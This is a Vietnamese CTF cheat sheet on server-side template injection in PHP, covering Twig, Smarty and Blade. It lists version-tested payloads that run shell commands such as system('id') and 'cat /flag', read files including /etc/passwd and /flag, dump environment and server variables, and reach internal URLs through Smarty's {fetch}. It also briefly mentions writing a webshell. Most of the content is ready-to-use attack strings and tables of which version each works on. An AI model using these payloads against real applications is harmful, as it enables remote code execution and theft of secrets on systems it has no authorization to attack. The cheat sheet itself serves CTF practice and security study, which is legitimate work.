# SSTI trong PHP

Hai engine hay gặp nhất trong bài PHP là **Twig** (Symfony, Drupal, rất nhiều dự án độc lập) và **Smarty** (các hệ thống cũ). Điều quan trọng nhất ở trang này: **phiên bản quyết định payload**. Cùng một payload có thể chạy ngon trên Smarty 4 nhưng lỗi cú pháp trên Smarty 5.

> **Đã chạy thử** trên PHP 8.5 với Twig 3.31 và 1.44, Smarty 3.1, 4.6 và 5.9. Phần Blade chưa chạy thử.

## Mục lục

- [Twig](#twig)
- [Smarty](#smarty)
- [Blade (Laravel)](#blade-laravel)
- [Lấy thông tin khi chưa chạy được lệnh](#lấy-thông-tin-khi-chưa-chạy-được-lệnh)

## Twig

Nhận diện: `{{7*7}}` ra `49`, `{{7*'7'}}` cũng ra `49` (khác Jinja2), `{{_self}}` in ra tên template.

**Chạy lệnh và đọc tệp** (Twig 3):

```text
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{['id',0]|sort('system')|join}}
{{['cat /flag']|filter('passthru')}}
{{['/flag']|map('file_get_contents')|join}}
```

Vì sao chạy được? Các bộ lọc `filter`, `map`, `sort` của Twig nhận vào một "hàm xử lý". Lập trình viên định truyền một hàm mũi tên như `x => x * 2`, nhưng Twig cũng chấp nhận **tên một hàm PHP dưới dạng chuỗi**. Thế là `['id']|filter('system')` gọi `system('id')`.

| Payload | Twig 3.31 | Twig 1.44 |
|---|---|---|
| `\|filter('system')`, `\|map('system')` | Chạy | Chạy |
| `\|sort('system')` | Chạy | Không |
| `\|map('file_get_contents')` | Chạy | Chạy |
| `{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}` | Không | Không |

Dòng cuối là payload Twig nổi tiếng nhất trên mạng, nhưng nó chỉ chạy trên các bản Twig 1.x **rất cũ**, khi `_self` còn trỏ tới đối tượng template. Đã thử trên Twig 1.44 và 3.31 đều không chạy. Gặp bài Twig thì hãy thử nhóm `filter`, `map` trước.

**Khi chạy trong Symfony**, có thêm vài biến tiện lợi (chưa thử):

```text
{{app.request.server.all|join(',')}}         biến môi trường và đường dẫn
{{'/etc/passwd'|file_excerpt(1,30)}}         đọc tệp (bộ lọc của Symfony)
```

**Twig ở chế độ sandbox** chặn các hàm và bộ lọc không nằm trong danh sách cho phép, và bắt buộc tham số của `filter`, `map` phải là hàm mũi tên. Khi đó hãy tìm các đối tượng do ứng dụng truyền vào template (ví dụ `user`) và xem chúng có phương thức nào nguy hiểm.

## Smarty

Nhận diện: `{7*7}` ra `49`, `{$smarty.version}` in ra phiên bản. Hãy **đọc phiên bản trước tiên**, vì Smarty 5 thay đổi rất nhiều.

| Payload | Smarty 3.1 | Smarty 4.6 | Smarty 5.9 |
|---|---|---|---|
| `{system('id')}` | Chạy | Chạy | Lỗi cú pháp |
| `{if system('id')}{/if}` | Chạy | Chạy | Lỗi cú pháp |
| `{'id'\|system}` | Chạy | Chạy | Lỗi cú pháp |
| `{$x='/flag'\|file_get_contents}{$x}` | Chạy | Chạy | Lỗi cú pháp |
| `{fetch file='/flag'}` | Chạy | Chạy | **Vẫn chạy** |

Smarty 3 và 4 cho phép gọi gần như mọi hàm PHP ngay trong template. Smarty 5 bỏ khả năng này (chỉ còn các hàm được đăng ký sẵn), nhưng thẻ `{fetch}` vẫn còn và **đọc được tệp bất kỳ** mà tiến trình PHP có quyền đọc. Với bài CTF chỉ cần đọc `/flag`, như vậy là đủ.

`{fetch}` còn nhận cả URL: `{fetch file='http://127.0.0.1:8080/admin'}`, tức là một dạng [SSRF](../SSRF/README.md) (chưa thử).

Đừng dùng `{include file='/flag'}` để đọc flag: Smarty sẽ dịch nội dung tệp như một template, mà `FLAG{...}` có dấu ngoặc nhọn nên gây lỗi cú pháp. `{fetch}` thì in nguyên văn.

Các payload cũ hơn bạn có thể gặp trên mạng: `{php}system('id');{/php}` chỉ chạy với lớp SmartyBC của Smarty 3, và `{Smarty_Internal_Write_File::writeFile(...)}` chỉ chạy trên Smarty 3 rất cũ.

## Blade (Laravel)

Blade là engine của Laravel. Bình thường template Blade nằm trong tệp, nên SSTI chỉ xảy ra khi ứng dụng dịch **chuỗi do người dùng nhập** bằng `Blade::render($chuoi)` (có từ Laravel 9). Các payload dưới đây chưa chạy thử:

```text
{{7*7}}
{{ system('id') }}
@php system('id'); @endphp
{!! file_get_contents('/flag') !!}
```

Blade biên dịch thành mã PHP thuần, nên tính được biểu thức là gọi được mọi hàm PHP.

## Lấy thông tin khi chưa chạy được lệnh

```text
{{constant('PHP_VERSION')}}                  Twig: phiên bản PHP
{{_self}}                                    Twig: tên template
{$smarty.version}                            Smarty: phiên bản
{$smarty.env.FLAG}                           Smarty: biến môi trường tên FLAG
{$smarty.server.SCRIPT_NAME}                 Smarty: biến của $_SERVER
```

Hai dòng `$smarty.env` và `$smarty.server` chạy cả trên Smarty 4 lẫn Smarty 5 (đã thử). Nhiều bài đặt flag trong biến môi trường, nên với Smarty 5, đây là cách lấy flag nhanh nhất bên cạnh `{fetch}`. Biết phiên bản PHP và thư mục web cũng giúp bạn chọn đúng payload, và biết chỗ ghi webshell nếu cần.
